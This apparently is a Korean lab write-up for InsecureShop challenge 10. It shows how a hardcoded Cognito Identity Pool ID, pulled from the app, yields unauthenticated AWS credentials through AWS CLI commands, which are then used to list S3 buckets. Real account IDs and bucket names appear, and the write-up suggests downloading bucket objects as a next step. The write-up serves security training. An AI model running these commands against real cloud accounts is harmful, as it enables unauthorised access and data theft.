# [InsecureShop] 10. AWS Cognito Misconfiguration (AWS Cognito 구성 오류)

- **취약점 유형:** AWS Cognito Misconfiguration
- **사용 도구:** JADX / AWS CLI
- **CWE:** CWE-732 (Incorrect Permission Assignment for Critical Resource)

---

## 1. Description (문제 개요)

> The misconfigured AWS Cognito instance can be used to access AWS S3 bucket.

잘못 구성된 AWS Cognito 인스턴스를 이용하면 AWS S3 버킷에 접근할 수 있습니다.

## 2. 분석 및 풀이 과정

### 분석

JADX에서 문자열 리소스(`res/values/strings.xml`)를 보면 Cognito Identity Pool ID가 평문으로 박혀 있습니다.

![JADX — strings.xml의 aws_Identity_pool_ID](images/image.png)

- Region: `us-east-1`
- Identity Pool ID: `us-east-1:7e9426f7-42af-4717-8689-00a9a4b65c1c`

> Identity Pool ID 자체는 "비밀"이 아니며 클라이언트에 노출될 수밖에 없습니다. 실제 문제는 **① 이 풀이 unauthenticated 접근을 허용**하고, **② 그 게스트 역할에 과도한 S3 권한이 붙어 있다**는 설정(misconfiguration)에 있습니다.

### 풀이 과정

AWS CLI만으로 재현합니다. (에뮬레이터·앱 실행 불필요, AWS 계정 불필요)

**① AWS CLI 설치 및 게스트 identity 발급 — 로그인 없이 진행합니다.**

```bash
winget install -e --id Amazon.AWSCLI

aws cognito-identity get-id --identity-pool-id us-east-1:7e9426f7-42af-4717-8689-00a9a4b65c1c --region us-east-1
```

```json
{ "IdentityId": "us-east-1:15f0125a-1f6e-c594-c056-039b189c1ce8" }
```

**② 임시 자격증명 획득**

```bash
aws cognito-identity get-credentials-for-identity --identity-id us-east-1:15f0125a-1f6e-c594-c056-039b189c1ce8 --region us-east-1
```

```json
{
    "Credentials": {
        "AccessKeyId": "ASIARL4ASLIP********",
        "SecretKey": "<re-daction>",
        "SessionToken": "<re-daction>",
        "Expiration": "2026-11-26T19:22:49+09:00"
    }
}
```

로그인이나 계정 없이 **임시 AWS 자격증명(STS, 약 1시간 유효)**이 발급됩니다.

**③ 자격증명 적용 (Windows cmd)**

```bash
set AWS_ACCESS_KEY_ID=<AccessKeyId>
set AWS_SECRET_ACCESS_KEY=<SecretKey>
set AWS_SESSION_TOKEN=<SessionToken>
```

**④ 신원 확인 — 어떤 역할인지 확인합니다.**

```bash
aws sts get-caller-identity
```

![image.png](images/image_1.png)

**`Cognito_InsecureshopUnauth_Role`**, 즉 인증 없는 게스트 역할을 그대로 떠맡았습니다(assumed-role). 계정 ID `094222047775`도 노출됩니다.

**⑤ S3 버킷 열거**

```bash
aws s3 ls
```

![image.png](images/image_2.png)

게스트 역할이 **`s3:ListAllMyBuckets`**까지 수행 가능하며, 이는 과도한 권한입니다. 버킷 3개가 열거됩니다.

## 3. Impact (파급효과)

**실제로 가능한 것 (검증한 사실)**

- 앱에서 추출한 Identity Pool ID만으로 **로그인 없이 임시 AWS 자격증명을 발급**받았습니다(`Cognito_InsecureshopUnauth_Role`).
- 그 역할로 **계정 전체 S3 버킷 목록 열거에 성공**했습니다(`elasticbeanstalk-us-west-2-094222047733`, `...-094222047775`, `geolocation-pocfiles`). 즉 unauthenticated 역할에 `s3:ListAllMyBuckets`가 부여된 과권한 상태입니다.
- AWS 계정 ID(`094222047775`)와 역할명이 노출되어 추가 정찰의 발판이 됩니다.

**추가로 가능할 수 있는 것 (추측 시나리오)**

- 역할의 S3 권한 범위에 따라 **버킷 내부 객체 열거·다운로드**(`aws s3 ls s3://<버킷>/`, `aws s3 cp ...`)가 가능할 수 있습니다. 민감 파일이 들어 있다면 정보 유출로 직결됩니다.
- 게스트 역할에 S3 외 다른 서비스 권한이 붙어 있다면 측면 이동(lateral movement)으로 확대될 수 있습니다.
- 노출된 계정 ID·역할명으로 IAM 정책을 추정하는 등 추가 공격 표면이 확장될 수 있습니다.

> 검증한 사실 : 인증 없는 임시 자격증명 발급과 그 역할을 이용한 S3 버킷 목록 열거까지 확인했습니다.
> 추측한 시나리오 : 버킷 객체 접근·다운로드, 타 서비스 권한을 통한 확대는 역할 정책에 따라 달라지며 아직 확인하지 못했습니다.

> ⚠️ 윤리·범위 주의: 이 Cognito 풀과 S3는 InsecureShop 저자가 실습용으로 공개해 둔 자원입니다. 목록 열거까지가 취약점 증명에 충분하며, 타인 데이터의 실제 다운로드·변경은 수행하지 않았습니다.

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - Cognito Identity Pool ID는 비밀이 아닙니다. 위험은 **unauthenticated 접근 허용과 게스트 역할의 과도한 권한**이라는 설정에 있습니다(최소권한 원칙 위반).
    - unauthenticated 역할은 "아무나" 떠맡을 수 있으므로, 거기에 붙은 모든 권한은 사실상 공개 권한이 됩니다.
- 풀이 과정에서 어려웠던 점
    - 앱 코드에 AWS SDK 사용부나 버킷명이 없어, 버킷은 코드가 아니라 **발급받은 자격증명으로 직접 열거**해야 했습니다.
    - 백엔드가 아직 살아 있는지 사전에 알 수 없어, `get-id`의 성공 여부로 확인했습니다(성공 시 풀이 활성 상태).

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)

> 하드코딩된 Pool ID 측면은 M1(Improper Credential Usage)에도 해당하며, 과도한 unauthenticated 역할 권한은 CWE-732(Incorrect Permission Assignment for Critical Resource), 접근 통제 미흡은 CWE-284(Improper Access Control)와 연관됩니다.

## 참고 자료

- InsecureShop 공식 저장소 (hax0rgb/InsecureShop) — 10번 "AWS Cognito Misconfiguration"
- https://vegetableworld.tistory.com/231
- AWS Cognito Identity (GetId / GetCredentialsForIdentity) 공식 문서
- JADX 디컴파일: res/values/strings.xml (aws_Identity_pool_ID)
- AWS CLI 재현 로그 (sts get-caller-identity / s3 ls)
